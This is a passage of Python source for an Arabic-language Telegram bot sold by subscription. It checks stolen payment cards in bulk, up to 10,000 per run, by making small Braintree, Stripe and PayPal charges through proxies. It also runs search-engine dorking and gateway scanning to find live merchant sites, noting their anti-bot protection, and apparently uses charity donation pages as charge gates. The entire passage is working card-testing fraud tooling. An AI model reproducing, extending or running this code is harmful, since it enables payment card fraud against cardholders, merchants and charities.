    if user_id != admin_id:
        bot.reply_to(message, premium_emoji("⛔ Admin only."))
        return
    if not _DORK_AVAILABLE:
        bot.reply_to(message, premium_emoji("❌ dork module not available. Install: pip install curl_cffi"))
        return

    args = message.text.split(maxsplit=1)
    if len(args) < 2 or not args[1].strip():
        bot.reply_to(message, premium_emoji(
            "🔍 <b>Usage:</b> <code>/dork keyword</code>\n"
            "مثال: <code>/dork shopify payment</code>"
        ), parse_mode='HTML')
        return

    query = args[1].strip()
    wait_msg = bot.reply_to(message, premium_emoji(
        f"🔍 <b>Dorking Brave Search...</b>\n"
        f"🎯 Query: <code>{query}</code>\n"
        f"⏳ ده ممكن ياخد 30-60 ثانية..."
    ), parse_mode='HTML')

    def _run():
        try:
            import asyncio
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            urls = loop.run_until_complete(_dork_mod.scrape_dork(query, max_pages=10))
            loop.close()
        except Exception as e:
            try:
                bot.edit_message_text(
                    premium_emoji(f"❌ <b>Dork failed:</b>\n<code>{str(e)[:200]}</code>"),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        if not urls:
            try:
                bot.edit_message_text(
                    premium_emoji("❌ <b>No URLs found.</b>"),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        try:
            bot.edit_message_text(
                premium_emoji(f"🔍 Dork رجّع {len(urls)} URL\n🧪 جاري فحص البوابات..."),
                message.chat.id, wait_msg.message_id, parse_mode='HTML'
            )
        except Exception:
            pass

        try:
            working = _gate_mod.scan_urls(urls) if _GATE_AVAILABLE else urls
        except Exception:
            working = urls

        if not working:
            try:
                bot.edit_message_text(
                    premium_emoji(f"⚠️ <b>مفيش مواقع فيها بوابة دفع</b>\nمن أصل {len(urls)} URL."),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        content = "\n".join(working) + "\n"
        safe_query = re.sub(r'[^\w\s-]', '', query).strip().replace(' ', '_')[:30]
        fname = f"dork_{safe_query}.txt"

        try:
            bot.edit_message_text(
                premium_emoji(
                    f"✅ <b>Dork + Gate اكتمل</b>\n"
                    f"📊 URLs: {len(urls)} → Working: <b>{len(working)}</b>\n"
                    f"📁 {fname}"
                ),
                message.chat.id, wait_msg.message_id, parse_mode='HTML'
            )
        except Exception:
            pass

        try:
            from io import BytesIO
            bot.send_document(
                message.chat.id,
                (fname, BytesIO(content.encode('utf-8'))),
                caption=premium_emoji(
                    f"🔍 <b>Dork Results</b>\n"
                    f"🎯 Query: <code>{query}</code>\n"
                    f"✅ Working sites: <b>{len(working)}</b>"
                ),
                parse_mode='HTML'
            )
        except Exception as e:
            bot.send_message(
                message.chat.id,
                premium_emoji(f"❌ فشل إرسال الملف: <code>{str(e)[:150]}</code>"),
                parse_mode='HTML'
            )

    threading.Thread(target=_run, daemon=True).start()


@bot.message_handler(commands=["refreshsites"])
def cmd_refresh_sites(message):
    """دور على مواقع جديدة بـ dork+gate وضيفهم لـ sites.txt بدون حذف الموجود."""
    user_id = message.from_user.id
    if user_id != admin_id:
        bot.reply_to(message, premium_emoji("⛔ Admin only."))
        return
    if not _DORK_AVAILABLE or not _GATE_AVAILABLE:
        bot.reply_to(message, premium_emoji("❌ dork/gate modules not available."))
        return

    args = message.text.split(maxsplit=1)
    if len(args) < 2 or not args[1].strip():
        bot.reply_to(message, premium_emoji(
            "🔄 <b>Usage:</b> <code>/refreshsites keyword</code>\n"
            "مثال: <code>/refreshsites shopify store</code>"
        ), parse_mode='HTML')
        return

    query = args[1].strip()
    wait_msg = bot.reply_to(message, premium_emoji(
        f"🔄 <b>Refreshing sites.txt...</b>\n"
        f"🎯 Query: <code>{query}</code>\n"
        f"⏳ ده ممكن ياخد 1-2 دقيقة"
    ), parse_mode='HTML')

    def _run():
        try:
            import asyncio
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            urls = loop.run_until_complete(_dork_mod.scrape_dork(query, max_pages=10))
            loop.close()
        except Exception as e:
            try:
                bot.edit_message_text(
                    premium_emoji(f"❌ Dork failed: <code>{str(e)[:150]}</code>"),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        if not urls:
            try:
                bot.edit_message_text(
                    premium_emoji("❌ No URLs from dork."),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        try:
            working = _gate_mod.scan_urls(urls)
        except Exception:
            working = []

        if not working:
            try:
                bot.edit_message_text(
                    premium_emoji(f"⚠️ مفيش مواقع شغالة من {len(urls)} URL."),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        existing = []
        if os.path.exists('sites.txt'):
            with open('sites.txt', 'r', encoding='utf-8') as f:
                existing = [l.strip() for l in f if l.strip() and not l.startswith('#')]

        merged = list(dict.fromkeys(existing + working))
        added = len(merged) - len(existing)

        bak = None
        if os.path.exists('sites.txt'):
            bak = f"sites.txt.bak_{int(time.time())}"
            try:
                import shutil
                shutil.copy2('sites.txt', bak)
            except Exception:
                bak = None

        with open('sites.txt', 'w', encoding='utf-8') as f:
            f.write("\n".join(merged))

        try:
            from gates.shopify.shopi import load_sites
            load_sites(force_reload=True)
        except Exception:
            pass

        try:
            bot.edit_message_text(
                premium_emoji(
                    f"✅ <b>sites.txt اتحدّث</b>\n\n"
                    f"➕ جديد: <b>{added}</b>\n"
                    f"📊 الإجمالي: <b>{len(merged)}</b>\n"
                    f"💾 Backup: <code>{bak or 'N/A'}</code>"
                ),
                message.chat.id, wait_msg.message_id, parse_mode='HTML'
            )
        except Exception:
            pass

    threading.Thread(target=_run, daemon=True).start()


def cleanup_old_checkers():
    global active_checkers
    current_time = time.time()
    to_delete = []
    for user_id, checker in active_checkers.items():
        if hasattr(checker, 'end_time') and checker.end_time and current_time - checker.end_time > 3600:
            to_delete.append(user_id)
    for user_id in to_delete:
        active_checkers.pop(user_id, None)
    with admin_checkers_lock:
        admin_checkers_list[:] = [
            c for c in admin_checkers_list
            if not (hasattr(c, 'end_time') and c.end_time
                    and current_time - c.end_time > 3600)
        ]
    gc.collect()
    logging.info(f"Cleaned up {len(to_delete)} old checkers")
    Timer(3600, cleanup_old_checkers).start()

@bot.callback_query_handler(func=lambda call: call.data.startswith("psh_"))
def handle_pause_shopify(call):
    user_id = int(call.data.split("_")[1])
    if user_id in active_checkers and isinstance(active_checkers[user_id], ShopiChecker):
        active_checkers[user_id].pause()
        bot.answer_callback_query(call.id, "⏸️ Paused")

@bot.callback_query_handler(func=lambda call: call.data.startswith("rsh_"))
def handle_resume_shopify(call):
    user_id = int(call.data.split("_")[1])
    if user_id in active_checkers and isinstance(active_checkers[user_id], ShopiChecker):
        active_checkers[user_id].resume()
        bot.answer_callback_query(call.id, "▶️ Resumed")

@bot.callback_query_handler(func=lambda call: call.data.startswith("stop_"))
def handle_stop_callback(call):
    user_id_to_stop = int(call.data.split("_")[1])
    if call.from_user.id == admin_id:
        if user_id_to_stop in active_checkers:
            active_checkers[user_id_to_stop].stop()
            bot.answer_callback_query(call.id, f"Scan for user {user_id_to_stop} has been stopped by admin. 🚫")
            try:
                bot.edit_message_text(f"Scan for user {user_id_to_stop} stopped by admin.", call.message.chat.id, call.message.message_id)
            except Exception as e:
                logging.warning(f"Failed to edit stop message after admin callback for {user_id_to_stop}: {e}")
                try:
                    bot.send_message(user_id_to_stop, "📢 إشعار من الأدمن: تم إيقاف الفحص الحالي الخاص بك.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'scan stopped by admin' message to {user_id_to_stop}: {e_send}")
        else:
            bot.answer_callback_query(call.id, "No active scan to stop for this user.")
            try:
                bot.edit_message_text("No active scan to stop for this user.", call.message.chat.id, call.message.message_id)
            except:
                 pass
    elif call.from_user.id == user_id_to_stop:
        if user_id_to_stop in active_checkers:
            active_checkers[user_id_to_stop].stop()
            bot.answer_callback_query(call.id, "Your scan has been stopped successfully. 🚫")
            try:
                bot.edit_message_text("Scan stopped by user.", call.message.chat.id, call.message.message_id)
            except Exception as e:
                logging.warning(f"Failed to edit stop message after callback for {user_id_to_stop}: {e}")
                try:
                    bot.send_message(user_id_to_stop, "The scan has been stopped as per your request. 🛑")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'scan stopped' confirmation to {user_id_to_stop}: {e_send}")
        else:
            bot.answer_callback_query(call.id, "You don't have any active scans to stop.")
            try:
                bot.edit_message_text("You don't have any active scans to stop.", call.message.chat.id, call.message.message_id)
            except:
                pass
    else:
        bot.answer_callback_query(call.id, "You cannot stop another user's scan.")
@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/bt') or m.text.startswith('.bt')))
def braintree_1usd_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
            return

        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text: input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
        else:
            parts = message.text.split(maxsplit=1)
            if len(parts) > 1: input_text = parts[1].strip()

        cards = parse_card_formats(input_text)
        if not cards:
            bot.reply_to(message, premium_emoji("❌ Usage: <code>/bt cc|mm|yy|cvv</code>"), parse_mode='HTML')
            return
        cards = cards[:10000]

        checker = BraintreeChecker(
            bot, user_id, message,
            gateway_func=braintree_1usd_check,
            gateway_key='braintree_1usd'
        )
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"Received {len(cards)} cards. Starting Braintree $1 Charge 💸..."))
        t = threading.Thread(target=checker.run, args=(cards,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock)


@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/sc') or m.text.startswith('.sc')))
def stripe_2usd_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
            return

        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text: input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
        else:
            parts = message.text.split(maxsplit=1)
            if len(parts) > 1: input_text = parts[1].strip()

        cards = parse_card_formats(input_text)
        if not cards:
            bot.reply_to(message, premium_emoji("❌ Usage: <code>/st2 cc|mm|yy|cvv</code>"), parse_mode='HTML')
            return
        cards = cards[:10000]

        checker = BraintreeChecker(
            bot, user_id, message,
            gateway_func=stripe_2usd_check,
            gateway_key='stripe_2usd'
        )
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"Received {len(cards)} cards. Starting Stripe $2 Charge 💸..."))
        t = threading.Thread(target=checker.run, args=(cards,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock)


@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/bp') or m.text.startswith('.bp')))
def braintree_paypal_checker(message):
    user_id = message.from_user.id
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
            return

        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
        else:
            parts = message.text.split(maxsplit=1)
            if len(parts) > 1:
                input_text = parts[1].strip()

        cards = parse_card_formats(input_text)
        if not cards:
            bot.reply_to(message, premium_emoji("❌ Usage: <code>/bp cc|mm|yy|cvv</code>"), parse_mode='HTML')
            return
        cards = cards[:10000]

        checker = BraintreeChecker(
            bot, user_id, message,
            gateway_func=bc_612_check,
            gateway_key='bt_612'
        )
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"Received {len(cards)} cards. Starting Braintree PayPal 🅿️..."))
        t = threading.Thread(target=checker.run, args=(cards,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock)

@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/pp') or m.text.startswith('.pp')))
def paypal_7usd_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
            return

        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
        else:
            parts = message.text.split(maxsplit=1)
            if len(parts) > 1:
                input_text = parts[1].strip()

        cards = parse_card_formats(input_text)
        if not cards:
            bot.reply_to(message, premium_emoji(
                "❌ Usage: <code>/pp cc|mm|yy|cvv</code>\n"
                "أو ارد على رسالة فيها كروت / ملف .txt."
            ), parse_mode='HTML')
            return
        cards = cards[:500]

        checker = BraintreeChecker(
            bot, user_id, message,
            gateway_func=paypal_7usd_check,
            gateway_key='paypal_7usd'
        )
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"Received {len(cards)} cards. Starting PayPal $7 Charge 💸..."))
        t = threading.Thread(target=checker.run, args=(cards,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock)

@bot.message_handler(commands=["gate"])
def cmd_gate(message):
    user_id = message.from_user.id
    if not check_membership(user_id, message.chat.id):
        return
    if not _GATE_AVAILABLE:
        bot.reply_to(message, premium_emoji("❌ gate module missing. Make sure gate.py is next to app.py"))
        return

    # ── Case 1: single URL in the command ──
    args = message.text.split(maxsplit=1)
    if len(args) >= 2 and args[1].strip().startswith(("http://", "https://")):
        target_url = args[1].strip()
        wait_msg = bot.reply_to(message, premium_emoji(
            f"🔍 Checking: <code>{target_url[:80]}</code>"
        ), parse_mode='HTML')

        def _run_single():
            try:
                r = _gate_mod.check_url(target_url)
            except Exception as e:
                try:
                    bot.edit_message_text(
                        premium_emoji(f"❌ Check failed: <code>{str(e)[:150]}</code>"),
                        message.chat.id, wait_msg.message_id, parse_mode='HTML'
                    )
                except Exception:
                    pass
                return

            status = r.get("status", "?")
            gateways = r.get("gateways") or []
            antibots = r.get("antibot") or []

            if status == "alive":
                head = "✅ <b>Site is LIVE</b>"
            elif status == "captcha":
                head = "⚠️ <b>Protected (captcha/cloudflare)</b>"
            elif status == "no_gateway":
                head = "❌ <b>No payment gateway detected</b>"
            else:
                head = "❌ <b>Site is DEAD or not responding</b>"

            gw_text = ", ".join(gateways) if gateways else "—"
            ab_text = ", ".join(antibots) if antibots else "—"

            try:
                bot.edit_message_text(
                    premium_emoji(
                        f"{head}\n\n"
                        f"🔗 <code>{target_url}</code>\n"
                        f"💳 Gateways: <b>{gw_text}</b>\n"
                        f"🛡️ Protection: <b>{ab_text}</b>"
                    ),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass

        threading.Thread(target=_run_single, daemon=True).start()
        return

    # ── Case 2: .txt file (reply) ──
    if not message.reply_to_message or not message.reply_to_message.document:
        bot.reply_to(message, premium_emoji(
            "📎 <b>Usage:</b>\n\n"
            "• Single URL:\n"
            "<code>/gate https://example.com</code>\n\n"
            "• Or a file:\n"
            "Upload a .txt with URLs and reply with <code>/gate</code>"
        ), parse_mode='HTML')
        return

    doc = message.reply_to_message.document
    if not doc.file_name or not doc.file_name.lower().endswith('.txt'):
        bot.reply_to(message, premium_emoji("❌ .txt files only"))
        return

    wait_msg = bot.reply_to(message, premium_emoji("📥 Downloading file..."), parse_mode='HTML')

    def _run():
        try:
            file_info = bot.get_file(doc.file_id)
            content = bot.download_file(file_info.file_path).decode('utf-8', errors='ignore')
        except Exception as e:
            try:
                bot.edit_message_text(
                    premium_emoji(f"❌ Download failed: <code>{str(e)[:150]}</code>"),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        urls = []
        seen = set()
        for line in content.splitlines():
            for m in re.finditer(r'https?://[^\s]+', line):
                u = m.group().rstrip('.,;:)')
                if u not in seen:
                    seen.add(u)
                    urls.append(u)

        if not urls:
            try:
                bot.edit_message_text(
                    premium_emoji("❌ No URLs found in file."),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        try:
            bot.edit_message_text(
                premium_emoji(f"🔍 Scanning <b>{len(urls)}</b> URLs...\n⏳ May take a minute"),
                message.chat.id, wait_msg.message_id, parse_mode='HTML'
            )
        except Exception:
            pass

        # ── Scan with live progress ──
        from concurrent.futures import ThreadPoolExecutor, as_completed
        detailed = []
        total = len(urls)
        done_count = [0]

        def _check_one(u):
            try:
                return _gate_mod.check_url(u)
            except Exception:
                return {"url": u, "status": "dead", "gateways": [], "antibot": []}

        try:
            with ThreadPoolExecutor(max_workers=50) as ex:
                futures = {ex.submit(_check_one, u): u for u in urls}
                for fut in as_completed(futures):
                    detailed.append(fut.result())
                    done_count[0] += 1
                    if done_count[0] % 25 == 0 or done_count[0] == total:
                        alive_so_far = sum(1 for r in detailed if r.get("status") == "alive")
                        try:
                            bot.edit_message_text(
                                premium_emoji(
                                    f"🔍 Scanning <b>{total}</b> URLs...\n\n"
                                    f"✅ Done: <b>{done_count[0]}</b> / {total}\n"
                                    f"🎯 Alive: <b>{alive_so_far}</b>"
                                ),
                                message.chat.id, wait_msg.message_id, parse_mode='HTML'
                            )
                        except Exception:
                            pass
        except Exception as e:
            try:
                bot.edit_message_text(
                    premium_emoji(f"❌ gate error: <code>{str(e)[:150]}</code>"),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        working = [r for r in detailed if r.get("status") == "alive"]

        if not working:
            try:
                bot.edit_message_text(
                    premium_emoji(f"⚠️ <b>No working sites found</b>\nOut of <b>{len(urls)}</b> URLs."),
                    message.chat.id, wait_msg.message_id, parse_mode='HTML'
                )
            except Exception:
                pass
            return

        # ── Build clean organized output file ──
        ts_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        lines = []
        lines.append("=" * 70)
        lines.append(f"  GATE SCAN RESULTS — {ts_str}")
        lines.append("=" * 70)
        lines.append(f"  Total scanned : {len(urls)}")
        lines.append(f"  Alive (kept)  : {len(working)}")
        lines.append(f"  Dead/skipped  : {len(urls) - len(working)}")
        lines.append("=" * 70)
        lines.append("")
        lines.append("FORMAT:  URL  |  GATEWAYS  |  PROTECTION")
        lines.append("-" * 70)
        lines.append("")

        for i, r in enumerate(working, 1):
            u = r["url"]
            gws = ", ".join(r.get("gateways", [])) or "none"
            ab = ", ".join(r.get("antibot", [])) or "none"
            lines.append(f"{i:>3}. {u}")
            lines.append(f"     Gateways   : {gws}")
            lines.append(f"     Protection : {ab}")
            lines.append("")

        lines.append("=" * 70)
        lines.append("  URLs ONLY (ready to paste into sites.txt)")
        lines.append("=" * 70)
        for r in working:
            lines.append(r["url"])

        body = "\n".join(lines) + "\n"

        try:
            from io import BytesIO
            bot.send_document(
                message.chat.id,
                ("gate_working.txt", BytesIO(body.encode('utf-8'))),
                caption=premium_emoji(
                    f"✅ <b>Gate Results</b>\n"
                    f"📥 Total: <b>{len(urls)}</b>\n"
                    f"🎯 Alive: <b>{len(working)}</b>"
                ),
                parse_mode='HTML'
            )
        except Exception as e:
            bot.send_message(
                message.chat.id,
                premium_emoji(f"❌ File send failed: <code>{str(e)[:150]}</code>"),
                parse_mode='HTML'
            )

        # Delete the scanning progress message after file is sent
        try:
            bot.delete_message(message.chat.id, wait_msg.message_id)
        except Exception:
            pass

    threading.Thread(target=_run, daemon=True).start()

def run_bot():
    print("\n" + "="*50)
    print(f"{'تم تشغيل البوت بنجاح':^50}")
    print(f"{'بوابة Stripe Auth و Stripe Donationو Paypal Custom 💰 💰 1$ (متسلسلة) بدون بروكسي':^50}")
    print("="*50 + "\n")
    
    init_db()
    verify_db_structure()
    update_subscriber_count()
    _ensure_user_proxies_dir()
    logging.info(f"User proxies dir ready: {USER_PROXIES_DIR}")
    
    # تشغيل خيط التحديث التلقائي لـ CharityStack
    try:
        from gates.luma import start_charity_auto_update
        start_charity_auto_update()
        logging.info("CharityStack auto-update thread started")
    except Exception as e:
        logging.error(f"Failed to start charity auto-update: {e}")
    
    conn = sqlite3.connect('subscriptions.db')
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT user_id FROM subscriptions')
        existing_subs = cursor.fetchall()
        for (user_id_sub,) in existing_subs:
            try:
                thread = threading.Thread(target=check_subscription_and_stop, args=(user_id_sub,))
                thread.daemon = True
                thread.start()
                logging.info(f"بدأ خيط فحص الاشتراك للمستخدم {user_id_sub}")
            except Exception as e:
                logging.error(f"خطأ في بدء خيط الاشتراك للمستخدم {user_id_sub}: {e}")
    except Exception as e:
        logging.error(f"خطأ في جلب المشتركين الحاليين: {e}")
    finally:
        conn.close()

    Timer(3600, cleanup_old_checkers).start()

    bot.infinity_polling(timeout=20, long_polling_timeout=30)

if __name__ == '__main__':
    if not os.path.exists('user_files'):
        os.makedirs('user_files')
    run_bot()